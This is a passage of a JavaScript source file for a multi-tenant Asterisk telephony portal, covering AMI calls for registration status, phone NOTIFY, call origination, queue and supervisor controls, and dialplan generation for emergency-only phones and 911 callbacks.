        .map((r) => [String(r.Endpoint || r.ObjectName || '').split(/[;@/]/)[0], r.Status]),
    );

    return trunks.map((t) => {
      const id = trunkId(t);
      const reg = byName.get(`${id}-reg`);
      const wantsRegistration = Boolean(t.registration && t.username);
      // Asterisk's own vocabulary, kept rather than flattened: Registered,
      // Rejected, Unregistered, Stopped and No Auth mean different things and
      // an operator chasing a trunk needs to know which one they have.
      const state = reg?.Status || null;
      const qualify = aorStatus.get(id) || null;

      return {
        id: t.id,
        name: t.name,
        provider: t.provider,
        host: t.host,
        registration: wantsRegistration,
        // Live, from the switch. Null when the switch cannot say.
        live_state: wantsRegistration ? state : qualify,
        registered: wantsRegistration
          ? /^Registered$/i.test(state || '')
          : /^(Reachable|NonQualified)$/i.test(qualify || ''),
        // Present only when the switch knows nothing about this trunk at all,
        // which means the generated config has not reached it.
        on_switch: wantsRegistration ? Boolean(reg) : aorStatus.has(id),
        detail: reg?.Status === 'Rejected' ? 'the carrier refused the registration' : null,
      };
    });
  }

  /**
   * Every device the portal knows about, and whether the switch has it.
   *
   * Driven from the devices table rather than from what PJSIP reports,
   * because the interesting row is the one PJSIP has *never heard of*: a
   * phone the portal provisioned that is missing from the switch is a phone
   * that cannot register, and listing only what Asterisk knows makes exactly
   * that case invisible. It used to derive the tenant by splitting the
   * endpoint name on its trailing digits, which quietly mis-assigned any
   * account whose slug ends in a number.
   */
  /**
   * Which lines have a handset actually registered right now.
   *
   * Separate from listRegistrations(), which asks the switch over AMI and
   * returns a row per device. This is read on the directory request the app
   * makes every time it comes to the front, so it costs one query and the
   * contact map already in memory, and never a round trip.
   *
   * The question it answers is the one a BLF lamp cannot: dialog-info reports
   * calls, and a phone that is unplugged has no calls in exactly the way a
   * phone sitting idle has no calls. Asterisk renders both as a terminated
   * dialog, so a key watching an unplugged desk phone showed it free -- and
   * somebody rang a phone in a drawer.
   *
   * Returns a Set of extension numbers. A line with several handsets counts as
   * registered if any one of them is, which is the same rule the hint uses:
   * one line ringing in two places is reachable while either answers. A test
   * phone is not a handset: nobody is at it.
   */
  registeredExtensions(tenantId) {
    const rows = db
      .prepare(
        `SELECT d.sip_username, e.number
           FROM devices d
           JOIN extensions e ON (d.extension_id = e.id OR d.hotdesk_extension_id = e.id)
          WHERE d.tenant_id = ? AND d.status = 'active' AND d.kind != 'test_phone'`,
      )
      .all(tenantId);
    const live = new Set();
    for (const r of rows) {
      // `registered`, not `reachable`. A contact existing is what registering
      // means; qualify failing makes a phone Unreachable while it is still a
      // phone somebody has plugged in and signed in, and dropping those to
      // dark would flicker every key behind a slow NAT.
      if (this.contacts.get(r.sip_username)?.registered) live.add(String(r.number));
    }
    return live;
  }

  async listRegistrations(tenantIds = null) {
    const res = await this.client.action({ Action: 'PJSIPShowEndpoints' });
    const onSwitch = new Map(
      (res.rows || [])
        .filter((r) => r.Event === 'EndpointList')
        .map((r) => [String(r.ObjectName), r]),
    );

    const set = tenantIds ? new Set(tenantIds) : null;
    const devices = db
      .prepare(
        `SELECT d.id, d.tenant_id, d.sip_username, d.label, d.kind, d.status, d.last_seen_at,
                e.number AS extension, e.display_name
           FROM devices d
           LEFT JOIN extensions e ON e.id = d.extension_id
          ORDER BY d.tenant_id, e.number, d.id`,
      )
      .all()
      .filter((d) => !set || set.has(d.tenant_id));

    return devices.map((d) => {
      const known = onSwitch.get(d.sip_username);
      const contact = this.contacts.get(d.sip_username);
      return {
        endpoint: d.sip_username,
        device_id: d.id,
        device_label: d.label,
        kind: d.kind,
        tenant_id: d.tenant_id,
        extension: d.extension ?? '',
        display_name: d.display_name || d.label || d.sip_username,
        // Three answers, and the middle one is the one worth having.
        //   Unknown     -- the portal provisioned it and the switch has never
        //                  heard of it: the config on disk is stale, so this
        //                  phone cannot register no matter what it does
        //   Unavailable -- the switch has it and nothing is registered
        //   Reachable   -- registered and answering qualify
        state: !known
          ? 'Unknown to switch'
          : contact?.reachable
            ? 'Reachable'
            : contact?.registered
              ? contact.status || 'Unreachable'
              : known.DeviceState === 'Not in use'
                ? 'Reachable'
                : 'Unavailable',
        on_switch: Boolean(known),
        registered: Boolean(contact?.registered) || known?.DeviceState === 'Not in use',
        contact: contact?.uri || known?.Contacts || '',
        // Same names the simulated driver uses, so the screens do not have to
        // know which switch they are looking at.
        latency_ms: contact?.round_trip_us ? Math.round(contact.round_trip_us / 1000) : null,
        user_agent: contact?.user_agent || '',
        last_seen_at: d.last_seen_at,
      };
    });
  }

  /**
   * Tells a registered phone to go and fetch its configuration again.
   *
   * The nearest thing to pushing a config to a handset that exists. It is
   * still a fetch: the NOTIFY carries no settings, it tells the phone that
   * something changed, and the phone then requests its file from wherever it
   * was already told to look. So it does nothing for a phone that has never
   * been provisioned -- that one does not know where to look, and is not
   * registered to be told.
   *
   * `Event: check-sync` is what Yealink, Polycom, Grandstream, Snom and Fanvil
   * all implement, under various names for the setting that enables it. A
   * phone with it switched off answers 200 and ignores it, which is
   * indistinguishable from success at this end -- so the portal reports what
   * it sent rather than claiming the phone acted on it.
   */
  /**
   * Start `res_pjsip_notify.so` on a switch that does not have it.
   *
   * Two actions, in this order, because they need *different AMI privileges*
   * and only one of them is granted by the manager.conf this platform ships.
   *
   *   ModuleLoad  needs `system`  -- granted:     write = system,call,originate
   *   Command     needs `command` -- not granted
   *
   * The first attempt at this used `Command: module load ...`, which is the
   * line the error message tells a human to type, and it was refused on every
   * standard install of this platform for a reason nothing reported: the
   * portal's own AMI user has no `command` permission and never had. The
   * button went on saying the module was not available, which was true, while
   * the portal's attempt to fix it failed silently one layer down.
   *
   * `Command` is kept as the second attempt for a deployment whose manager.conf
   * was widened by hand and narrowed elsewhere.
   *
   * Returns what the switch actually said when both fail. A refusal that does
   * not name its reason is how the first version of this went unnoticed --
   * "the module is not available" is identical whether the load was refused
   * for permission, the module is not installed, or the code never ran.
   */
  async #loadNotifyModule() {
    const refusals = [];
    const attempts = [
      { needs: 'system', fields: { Action: 'ModuleLoad', Module: 'res_pjsip_notify.so', LoadType: 'load' } },
      { needs: 'command', fields: { Action: 'Command', Command: 'module load res_pjsip_notify.so' } },
    ];

    for (const attempt of attempts) {
      const res = await this.client
        .action(attempt.fields)
        .catch((err) => ({ Response: 'Error', Message: err.message }));
      const said = String(res.Output || res.Message || '').trim();
      // `Response` is the authority: a CLI Command answers Success or, on
      // older switches, Follows -- so this asks whether it errored rather than
      // whether it succeeded. The prose test is for a Command that reports its
      // failure in the output with a Success response, which is Asterisk's
      // habit for a CLI verb that ran and did not work.
      const refused =
        /error/i.test(res.Response || '')
        || /No such command|not found|Unable to|Module not found|does not exist/i.test(said);
      if (!refused) return { loaded: true };
      refusals.push(`${attempt.fields.Action} (needs AMI "${attempt.needs}") said "${said || 'nothing'}"`);
    }
    const why = refusals.join(', and ');
    return { loaded: false, why, remedy: loadRemedy(why) };
  }

  async notifyEndpoint(endpoint, event = 'check-sync') {
    // Here rather than on the buttons, because several things tell a phone to
    // read its file and any of them would end the call.
    // The switch is only asked about a phone it has been heard to have a call on.
    const busy = [...this.live.values()].some((c) => endpointOf(c.channel) === endpoint);
    if (busy && (await this.endRefusedOn(endpoint))) return { success: false, message: ON_EMERGENCY_CALL };

    const send = () =>
      this.client.action({ Action: 'PJSIPNotify', Endpoint: endpoint, Variable: `Event=${event}` });

    let res = await send();
    let note = '';
    let refused = '';

    // The one failure this can fix rather than describe.
    //
    // `res_pjsip_notify.so` is the only module on this platform that a single
    // feature depends on and nothing else does, so a switch can be entirely
    // healthy -- registering phones, carrying calls, answering every other AMI
    // action here -- and simply not have it. Answering that with a paragraph
    // of instructions is a correct diagnosis that still leaves somebody to go
    // and type it on a machine they may not be sitting at.
    //
    // This portal already issues `module reload` on the same connection every
    // time it syncs configuration, so loading one is not a new kind of power
    // over the switch: it is the one already being used, and it is additive
    // and reversible -- it starts a module that answers one AMI action and
    // changes nothing about call handling. Attempted once per press, and only
    // for this failure, so a switch that refuses is not asked in a loop and a
    // phone that is merely unregistered never has its switch altered.
    if (!/success/i.test(res.Response || '') && missingNotifyModule(String(res.Message || res.Output || ''))) {
      const load = await this.#loadNotifyModule();
      if (load.loaded) {
        res = await send();
        if (/success/i.test(res.Response || '')) {
          // Loaded live, and live only. Asterisk reads modules.conf at start,
          // so without the line this comes back at the next restart -- as the
          // same button silently failing again, on a switch somebody now
          // believes is fixed.
          note =
            'The switch was missing res_pjsip_notify.so and the portal loaded it. Add '
            + '"load => res_pjsip_notify.so" to modules.conf so it survives an Asterisk restart.';
        }
      } else {
        refused = notifyUnloadable(load.remedy, load.why);
      }
    }

    const message = String(res.Message || res.Output || '').trim();
    const success = /success/i.test(res.Response || '');
    return {
      success,
      message: success ? message || 'NOTIFY sent' : refused || notifyFailure(message),
      ...(note ? { note } : {}),
    };
  }

  /**
   * `device` names the phone to ring, by its SIP user name, instead of the
   * first on the line. `timeoutMs` is how long it may ring, and asks for
   * `outcome` as well: a promise of 'answered', 'busy', 'no_answer',
   * 'not_connected' or, when the switch never said, 'unknown'. Without the
   * two, the action sent is the one it has always been.
   */
  async originate({ tenantId, from, to, device: chosen, timeoutMs }) {
    // The person's handset, by device name -- see lineDevices. Click-to-call
    // used to originate on `PJSIP/<slug>-<extension>`, an endpoint no real
    // account has, and the switch refused every call with a channel it had
    // never heard of. The first device on the line is the desk phone in
    // every fixture this project has; a person with several picks up
    // whichever rings.
    const device = chosen ?? lineDevices(tenantId, from)[0];
    if (!device) return { success: false, message: `No handset is registered on ${from}` };
    const fields = {
      Action: 'Originate',
      Channel: `PJSIP/${device}`,
      Context: `tenant-${tenantId}`,
      Exten: to,
      Priority: 1,
      CallerID: from,
      ...(timeoutMs ? { Timeout: timeoutMs } : {}),
      Variable: REDIRECT_WATCH_VARIABLE(tenantId),
      Async: 'true',
    };
    if (!timeoutMs) {
      const res = await this.client.action(fields);
      return { success: /success/i.test(res.Response || ''), message: res.Message };
    }
    this.ringingForClick.set(device, '');
    const over = () => {
      const status = this.ringingForClick.get(device);
      this.ringingForClick.delete(device);
      return status;
    };
    try {
      const res = await this.client.originate(fields, { waitMs: timeoutMs + 2000 });
      return {
        success: /success/i.test(res.Response || ''),
        message: res.Message,
        outcome: res.outcome.then((e) => originateOutcome(e, over())),
      };
    } catch (err) {
      over();
      throw err;
    }
  }

  /**
   * One queue as the switch sees it this second: who is waiting and for how
   * long, and each agent's state. Asking also makes app_queue re-read the
   * queue, so it is cheap to call on every wallboard refresh.
   */
  async queueStatus(name) {
    const res = await this.client.action({ Action: 'QueueStatus', Queue: name });
    const rows = res.rows || [];
    const params = rows.find((r) => r.Event === 'QueueParams' && r.Queue === name) ?? null;
    return {
      found: Boolean(params),
      params,
      members: rows.filter((r) => r.Event === 'QueueMember' && r.Queue === name),
      entries: rows.filter((r) => r.Event === 'QueueEntry' && r.Queue === name),
    };
  }

  /**
   * Log an agent in or out, or put them on a break, from the portal: a call
   * into the account's qctl context, whose extension does the pausing (see
   * services/queue-dialplan.js for why it is not QueuePause).
   */
  async agentControl({ tenantId, queueNumber, extNumber, op }) {
    const exten = agentControlExten(op, queueNumber, extNumber);
    if (!exten) return { success: false, message: 'Unknown agent action' };
    const res = await this.client.action({
      Action: 'Originate',
      Channel: `Local/${exten}@qctl-${Number(tenantId)}/n`,
      Application: 'Wait',
      Data: '1',
      Variable: 'CDR_PROP(disable)=1',
      Async: 'true',
    });
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  /**
   * Ring a supervisor's phone and, when they answer, connect them to a line's
   * call to listen, whisper or barge. The listening happens in the account's
   * spy context, which only exists while the account has monitoring on and
   * only names that account's own phones.
   */
  async monitorCall({ tenantId, supervisorNumber, targetNumber, mode, letter }) {
    const devices = lineDevices(tenantId, supervisorNumber);
    // A registered device first, so the call rings a phone that can answer.
    const device = devices.find((d) => this.contacts.has(d)) ?? devices[0];
    if (!device) return { success: false, message: `No handset is set up on ${supervisorNumber}` };
    const res = await this.client.action({
      Action: 'Originate',
      Channel: `PJSIP/${device}`,
      Context: `spy-${Number(tenantId)}`,
      Exten: `${letter}${targetNumber}`,
      Priority: 1,
      CallerID: `"${mode} ${targetNumber}" <${targetNumber}>`,
      Variable: `CDR_PROP(disable)=1,${REDIRECT_WATCH_VARIABLE(tenantId)}`,
      Async: 'true',
    });
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  async hangup(uniqueid) {
    const res = await this.client.action({ Action: 'Hangup', Channel: uniqueid });
    return { success: /success/i.test(res.Response || '') };
  }

  /**
   * The manual open/closed override, written where the dialplan reads it.
   *
   * Asterisk's own database rather than the generated config, and that is the
   * whole point: somebody closing the office early presses a button and the
   * next call is answered by the night greeting. Compiled into the dialplan it
   * would wait for a config sync -- a minute on a cron, and forever after a
   * sync that failed -- which is useless for the one thing this is for.
   *
   * `auto` deletes the key rather than storing the word. An absent key is what
   * the dialplan already treats as "follow the schedule", so a switch that has
   * never been written to behaves correctly, and clearing the override leaves
   * nothing behind to go stale.
   */
  /**
   * A hot-desk sign-in lock, where the dialplan checks it before asking for
   * a PIN (services/hotdesk.js). `until` is a Unix time; 0 lifts the lock.
   * The switch's own database for the same reason as night mode: a lock that
   * waited for a config sync would let the guessing go on meanwhile.
   */
  async setHotDeskLock(tenantId, number, until) {
    return this.#lockUntil(`hotdesk/${Number(tenantId)}`, `lock-${String(number).replace(/\D/g, '')}`, until);
  }

  /** The same for a mailbox after too many wrong voicemail PINs (services/mailbox-lock.js). */
  async setMailboxLock(tenantId, mailbox, door, until) {
    return this.#lockUntil(`vmlock/${Number(tenantId)}`, `${String(mailbox).replace(/\D/g, '')}-${door === 'own' ? 'own' : 'phone'}`, until);
  }

  async #lockUntil(family, key, until) {
    const res = Number(until) > 0
      ? await this.client.action({ Action: 'DBPut', Family: family, Key: key, Val: String(Math.floor(until)) })
      : await this.client.action({ Action: 'DBDel', Family: family, Key: key });
    const message = String(res.Message || res.Output || '').trim();
    return { success: /success/i.test(res.Response || '') || /does not exist/i.test(message), message };
  }

  /** The portal's answer to a hot desk sign-in step, which the call is waiting for (services/hotdesk.js). */
  async setHotDeskResult(tenantId, endpoint, verdict) {
    const res = await this.client.action({
      Action: 'DBPut',
      Family: `hotdesk/${Number(tenantId)}`,
      Key: `result-${String(endpoint).replace(/[^A-Za-z0-9._-]/g, '')}`,
      Val: String(verdict).replace(/[^a-z]/g, ''),
    });
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  /** What became of a forwarding or do-not-disturb code, which the call is waiting for (renderStarCodes). */
  async setFeatureResult(tenantId, endpoint, id, verdict) {
    const name = (v) => String(v).replace(/[^A-Za-z0-9._-]/g, '');
    const res = await this.client.action({
      Action: 'DBPut',
      Family: `feature/${Number(tenantId)}`,
      Key: `result-${name(endpoint)}`,
      Val: `${String(verdict).replace(/[^a-z]/g, '')}.${name(id)}`,
    });
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  /** Whether an outside phone just picked up is asked for a key, left where that call looks for it. */
  async setForwardAskResult(tenantId, id, answer) {
    const res = await this.client.action({
      Action: 'DBPut',
      Family: `fwdask/${Number(tenantId)}`,
      Key: String(id).replace(/[^A-Za-z0-9._-]/g, ''),
      Val: String(answer).replace(/[^a-z]/g, ''),
    });
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  async setNightMode(tenantId, mode, scheduleId = null) {
    const family = 'nightmode';
    // A named schedule's own button (services/schedules.js) has a key of its own.
    const key = scheduleId ? `schedule-${Number(scheduleId)}` : `tenant-${tenantId}`;
    const res =
      mode === 'auto'
        ? await this.client.action({ Action: 'DBDel', Family: family, Key: key })
        : await this.client.action({ Action: 'DBPut', Family: family, Key: key, Val: mode });
    const message = String(res.Message || res.Output || '').trim();
    // DBDel answers "Database entry does not exist" when there was no
    // override, which is the state being asked for -- not a failure.
    const ok = /success/i.test(res.Response || '') || /does not exist/i.test(message);
    return { success: ok, mode, message: message || 'night mode set' };
  }

  /**
   * Reload one module, and read Asterisk's prose rather than assume.
   *
   * Its own method because the modules that matter are not interchangeable
   * and the names are the part people get wrong: there is no `voicemail
   * reload` or `parking reload`, and asking for one is answered "No such
   * command" while the portal reports success on top of it.
   */
  async reloadModule(name) {
    const res = await this.client
      .action({ Action: 'Command', Command: `module reload ${name}` })
      .catch((err) => ({ Output: `could not be asked: ${err.message}` }));
    const output = String(res.Output || res.Message || '').trim();
    const failed = /No such command|Command .* not found|Unable to|could not be asked/i.test(output);
    return { success: !failed, message: output || 'reload issued' };
  }

  /**
   * Every generated file re-read, gracefully.
   *
   * One module reload per file the sync writes -- dialplan, PJSIP, features,
   * voicemail, parking -- each of which swaps configuration in memory and
   * leaves every channel already up exactly as it was. Never `core restart`,
   * which would drop them, and never `core reload`, which reloads every
   * module on the switch for a change that touched one account's dialplan.
   *
   * This used to reload PJSIP alone, so the button re-read the endpoints
   * and left a rebuilt ring group as it was. `success: true` used to be
   * unconditional too; Asterisk answers a CLI command with prose, not a
   * status, so the text is the only thing there is to read, and it is read
   * per command.
   */
  async reload() {
    const reloads = [];
    for (const command of GRACEFUL_RELOADS) {
      let output;
      try {
        const res = await this.client.action({ Action: 'Command', Command: command });
        output = String(res.Output || res.Message || '').trim();
      } catch (err) {
        output = `Error: ${err.message}`;
      }
      const ok = !/No such command|Command .* not found|Unable to|reported a reload failure|not loaded|^Error/im.test(output);
      reloads.push({ command, ok, detail: (output.split('\n')[0] || 'reload issued').slice(0, 200) });
    }
    const failed = reloads.filter((r) => !r.ok);
    return {
      success: failed.length === 0,
      reloads,
      message: failed.length
        ? `${failed.length} reload(s) refused: ${failed.map((f) => `${f.command} -- ${f.detail}`).join('; ')}`
        : `${reloads.length} modules reloaded gracefully`,
    };
  }
}

/**
 * How long a person's phones ring before the caller goes to voicemail.
 *
 * It was 20 seconds, written into the dialplan in two places, so "it goes to
 * voicemail too fast" and "it rings forever before anyone can leave a
 * message" both had no answer anywhere in the portal.
 *
 * Clamped rather than trusted. The column has a default and a UI that offers
 * sensible values, but the dialplan is generated text: a zero would ring
 * indefinitely with no way to leave a message, and something absurd would
 * hold a channel open. Five seconds is about one ring; two minutes is longer
 * than anyone waits.
 */
function ringTime(ext) {
  const seconds = Number(ext?.ring_timeout);
  if (!Number.isFinite(seconds) || seconds <= 0) return 20;
  return Math.min(120, Math.max(5, Math.round(seconds)));
}

const tenantIdFromContext = (ctx) => {
  const m = /^tenant-(\d+)/.exec(ctx || '');
  return m ? Number(m[1]) : null;
};

/**
 * How long the switch has been up, from the date and time it reports.
 *
 * AMI gives the startup moment with no timezone on it, in the switch's own
 * local time. That is the same clock as this process on the single-host
 * deployment these scripts assume; on a split one it would be off by the
 * difference between the two.
 *
 * So the result is checked rather than trusted: a negative uptime or one
 * longer than a decade means the two clocks disagree, and null -- "not
 * known" -- is better than a dashboard confidently reporting that Asterisk
 * has been up since before it was written.
 */
/**
 * The version, short enough for a badge.
 *
 * A distribution's package version is mostly packaging: Debian's Asterisk 20.6
 * reports `20.6.0~dfsg+~cs6.13.40431414-2build5`, which is accurate, useless
 * at a glance, and long enough to push the channel count off the end of the
 * banner it shares.
 *
 * Only the packaging suffix goes -- everything from the first `~` or `+`,
 * which is where a distribution's own numbering starts and upstream's ends.
 * Nothing else is touched, so `certified/20.7-cert1` and a GIT build survive
 * intact rather than being trimmed to something that no longer identifies
 * what is running. The full string is still reported as `version`, and is
 * what the Settings card shows.
 */
export function shortVersion(v) {
  if (!v) return null;
  const trimmed = String(v)
    .replace(/^asterisk\s+/i, '')
    .split(/[~+]/)[0]
    .trim();
  return trimmed || String(v);
}

function uptimeFrom(date, time) {
  if (!date || !time) return null;
  const started = Date.parse(`${date}T${time}`);
  if (Number.isNaN(started)) return null;
  const seconds = Math.floor((Date.now() - started) / 1000);
  if (seconds < 0 || seconds > 10 * 365 * 24 * 3600) return null;
  return seconds;
}

/**
 * Whose call this is, from the accountcode the switch carries on the channel.
 *
 * Same `tenant-<id>` spelling as the context on purpose: one shape to
 * recognise, and an operator reading `accountcode` in a CDR or on a CLI
 * `core show channel` sees something they can act on rather than a bare
 * number.
 */
/** Whether a call record ended within the last two minutes, by the switch's clock. */
const recentlyEnded = (e, now = Date.now()) => {
  const ended = Date.parse(`${switchTimeToUtc(e.EndTime || e.StartTime).replace(' ', 'T')}Z`);
  return Number.isFinite(ended) && now - ended < 120_000;
};

const tenantIdFromAccount = (code) => {
  const m = /^tenant-(\d+)$/.exec(String(code || '').trim());
  return m ? Number(m[1]) : null;
};

// ------------------------------------------------------------ config gen ---

/**
 * Renders the pjsip.conf fragment for a tenant (static-file deployments).
 *
 * One endpoint per *device*, not per extension: each thing that registers
 * needs its own credential and AOR. Two devices on one extension is how a
 * desk phone and a softphone ring as one person.
 */
/**
 * A pickup group's name as PJSIP sees it.
 *
 * Carries the tenant, because named groups are a switch-wide namespace: two
 * accounts that both call a group "sales" would be answering each other's
 * ringing phones, which is the worst possible tenancy leak -- a stranger
 * hears a live call and nothing anywhere records that it happened.
 */
const pickupGroupName = (g) => `t${g.tenant_id}-pickup-${g.id}`;

/** Where a test phone's calls start. See renderTestPhones. */
const TEST_CONTEXT = (tenantId) => `testphone-${tenantId}`;

/** Where the calls of a phone kept for emergency calls start. See renderEmergencyOnly. */
const EMERGENCY_ONLY_CONTEXT = (tenantId) => `emergency-only-${tenantId}`;

/** Where a call to one of the account's numbers first asks for such a phone. See renderEmergencyBack. */
const EMERGENCY_BACK_CONTEXT = (tenantId) => `e911-back-${tenantId}`;

/**
 * What keeps such a phone's calls where they start: it can neither transfer a
 * call nor forward one that rings it into the account.
 */
const emergencyOnlyEndpoint = (tenant) => [
  'allow_transfer=no',
  `set_var=__FORWARD_CONTEXT=${EMERGENCY_ONLY_CONTEXT(tenant.id)}`,
  `set_var=__TRANSFER_CONTEXT=${EMERGENCY_ONLY_CONTEXT(tenant.id)}`,
];

/**
 * How long after an emergency call the account's number goes on ringing the
 * phone that made it, in seconds. Two hours for 911, 988 and 711: a dispatcher
 * who is cut off rings back at once, and a responder at the wrong door may do
 * it much later. A quarter of an hour for 933, which is long enough for an
 * administrator to dial it, hang up and ring the number to hear the phone ring.
 */
const RING_BACK_SECONDS = { 933: 15 * 60 };
const RING_BACK_DEFAULT = 2 * 60 * 60;

/** Until when that is, kept on the switch: written by the call, not by the portal, which may be down. */
const ringBackUntil = (tenantId, endpoint) => `DB(e911back/${tenantId}/${endpoint})`;

/** The phones on an account that are kept for emergency calls, with the line each is on. */
function emergencyOnlyPhones(tenantId) {
  return db
    .prepare(
      `SELECT d.id, d.sip_username, d.label, d.status, d.extension_id, e.number, e.outbound_cid
         FROM devices d
         LEFT JOIN extensions e ON e.id = d.extension_id
        WHERE d.tenant_id = ? AND d.status = ? AND d.kind != 'test_phone'
        ORDER BY d.id`,
    )
    .all(Number(tenantId), EMERGENCY_ONLY);
}

/**
 * Everything a phone kept for emergency calls can dial.
 *
 * It is a phone on a desk or a wall whose line, or whose person, was switched
 * off (lib/leaver.js). The people standing next to it do not know that, and
 * the law is about the phone: it must still reach 911. So it stays signed in,
 * and this is all it has -- 911, the 933 test, 988 and 711.
 *
 * NOTHING HERE PLACES AN EMERGENCY CALL. Each entry hands the call to the
 * account's own, in the account's own context, where every other phone's 911
 * call is placed: the same address, the same roads to the carrier and the same
 * notice on site, and the call is recorded there as theirs are. An entry
 * written here as well would be the copy that is forgotten the day the other
 * one is changed.
 *
 * The one line ahead of that notes when the call was made, so that somebody
 * ringing back is put through to this phone (renderEmergencyBack). A Set() of
 * a value the switch works out by itself: it cannot fail in a way that ends
 * the call, as the lines of the location table cannot.
 *
 * 988 and 711 are left out where the account's own context does not answer
 * them, because a parking lot holds the number (renderAlwaysConnected).
 *
 * The rest is refused aloud, in the account's activity log as well. Which
 * patterns matters more than it looks. A phone that sends its digits one at a
 * time is answered by the first thing that matches what it has sent so far, so
 * nothing here may match the beginning of 911, 9911, 933, 988 or 711, with or
 * without a plus.
 */
function renderEmergencyOnly(tenant, answered) {
  if (!emergencyOnlyPhones(tenant.id).length) return [];
  const L = [`[${EMERGENCY_ONLY_CONTEXT(tenant.id)}]  ; phones that make emergency calls only`];
  for (const number of [...NEVER_CHECKED, '9911'].filter((n) => answered.has(n))) {
    const reached = number === '9911' ? '911' : number;
    const forms = number === '9911' ? [number] : [number, `+${number}`, `+1${number}`];
    // And with *67 in front, which somebody who always dials it does here too,
    // or twice, on a phone that puts it there by itself as well.
    const hidden = forms.map(withHideCode);
    for (const dialled of [...forms, ...hidden, ...hidden.map(withHideCode)]) {
      L.push(
        `exten => ${dialled},1,Set(${ringBackUntil(tenant.id, '${CHANNEL(endpoint)}')}=$[\${EPOCH} + ${RING_BACK_SECONDS[reached] ?? RING_BACK_DEFAULT}])`,
        ` same => n,Goto(tenant-${tenant.id},${number},1)`,
        '',
      );
    }
  }
  for (const pattern of ['_XXXX!', '_[0-8]XX', '_9[0-8]X', '_99[02-9]', '_+XXXXX!', '_*!', '_#!']) {
    L.push(`exten => ${pattern},1,Set(DIALNUM=\${FILTER(0-9+*#,\${EXTEN})})`, ' same => n,Goto(emergency_only,1)');
  }
  L.push('', ...refusalLines(tenant, 'emergency_only', 'this phone makes emergency calls only', 'ss-noservice'));
  return L;
}

/**
 * The account's numbers that ring a phone kept for emergency calls when a
 * dispatcher rings back, each with the phones it rings.
 *
 * Such a phone's line is switched off, so its number says "not in service" --
 * to a dispatcher as well, who was on the line to somebody in trouble a minute
 * ago. Two kinds of number are put right: one routed to the phone's own line,
 * and one its call goes out with that reaches nobody. A number that rings
 * somebody else -- a reception, a menu -- is rung back there, as it is for
 * every other phone.
 */
function emergencyBackNumbers(tenant) {
  const phones = emergencyOnlyPhones(tenant.id);
  if (!phones.length) return new Map();
  const numbers = callbackNumbers(tenant.id);
  const found = new Map();
  for (const phone of phones) {
    const location = locationFor(phone.id);
    const { dialplan } = emergencyCallback(tenant, phone, { location, numbers });
    const sent = [
      dialplan, location?.registered_callback, location?.callback_number, phone.outbound_cid, tenant.default_outbound_cid,
    ].map((n) => callbackE164(n)).filter(Boolean);
    for (const n of numbers) {
      const own = phone.extension_id && n.type === 'extension' && n.destination_id === phone.extension_id;
      const nobody = n.reach === 'nobody' && !['fax', 'conference'].includes(n.type) && sent.includes(callbackE164(n.e164));
      if (!own && !nobody) continue;
      if (!found.has(n.e164)) found.set(n.e164, { phones: [], line: own ? phone.extension_id : null });
      const entry = found.get(n.e164);
      entry.phones.push(phone);
      if (own) entry.line = phone.extension_id;
    }
  }
  return found;
}

/**
 * Asked first by a call to one of those numbers, before a blocked-caller list,
 * a spam verdict or the opening hours can keep a dispatcher out: has a phone
 * kept for emergency calls just made one? If not, which is nearly always, the
 * call goes on exactly as it would have.
 *
 * If so the phone rings. With the line's own phones where the line is still in
 * service, since the caller may be anybody and it is their number too; on a
 * line that is switched off, alone, and for a full minute. After that minute
 * the caller hears that nobody answered, and not that the number does not
 * exist: a dispatcher told that would not try again.
 */
function renderEmergencyBack(tenant, numbers, exts) {
  if (!numbers.size) return [];
  const L = [`[${EMERGENCY_BACK_CONTEXT(tenant.id)}]  ; a call back to a phone that makes emergency calls only`];
  for (const [e164, { phones, line }] of numbers) {
    L.push(
      `exten => ${e164},1,Set(E911_BACK=)`,
      // No call can have been noted for later than this. One that was, by a
      // switch whose clock was wrong at the time, is not believed: it would
      // send this number's callers to that phone for months.
      ` same => n,Set(E911_LATEST=$[\${EPOCH} + ${RING_BACK_DEFAULT} + 60])`,
    );
    for (const phone of phones) {
      const until = `\${${ringBackUntil(tenant.id, phone.sip_username)}}`;
      L.push(` same => n,ExecIf($["${until}" > "\${EPOCH}" & "${until}" <= "\${E911_LATEST}"]?Set(E911_BACK=\${E911_BACK}&PJSIP/${phone.sip_username}))`);
    }
    L.push(
      ' same => n,GotoIf($["${E911_BACK}" = ""]?no)',
      ` same => n,Verbose(0,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) call to ${e164} rings the phone that made an emergency call)`,
    );
    const ext = exts.find((e) => e.id === line && e.status === 'active' && (!e.holder_status || e.holder_status === 'active'));
    if (ext) {
      const plain = !ext.dnd && !ext.call_forward && (ext.assigned_type ?? 'user') === 'user' && !['fax', 'paging'].includes(ext.kind);
      const beside = plain ? lineTargets(tenant.id, ext.number) : '';
      L.push(` same => n,Dial(\${E911_BACK:1}${beside ? `&${beside}` : ''},${ringTime(ext)},ri)`);
    } else {
      L.push(
        ' same => n,Dial(${E911_BACK:1},60,ri)',
        ' same => n,Hangup(${IF($["${DIALSTATUS}" = "BUSY"]?17:19)})',
      );
    }
    L.push(' same => n(no),Return()', '');
  }
  return L;
}

/**
 * What a test phone's endpoint has that a phone's does not.
 *
 * Its calls start in a context of their own. The three variables, inherited by
 * every channel its calls make, keep them there: where a call goes when the
 * phone that is rung forwards it, where it goes when somebody transfers it,
 * and which calls are a test phone's, for the voicemail menus that can ring an
 * extension. The lamps are still the account's own.
 *
 * And it signs in from this machine only, where that is where the switch is:
 * see testPhoneAddresses in lib/test-phone-calls.js.
 */
function testEndpoint(tenant) {
  const from = testPhoneAddresses();
  return [
    `subscribe_context=tenant-${tenant.id}`,
    `set_var=__FORWARD_CONTEXT=${TEST_CONTEXT(tenant.id)}`,
    `set_var=__TRANSFER_CONTEXT=${TEST_CONTEXT(tenant.id)}`,
    'set_var=__TEST_PHONE=1',
    ...(from ? ['deny=0.0.0.0/0', 'deny=::/0', ...from.map((a) => `permit=${a}/${a.includes(':') ? 128 : 32}`)] : []),
  ];
}

/**
 * Everything a test phone can call, on an account that has one.
 *
 * A test phone (services/test-phones.js) is an account on the switch like any
 * other, so in the account's own context it was a phone nobody had counted, on
 * no 911 list, that could dial 911, outside numbers and everything a menu
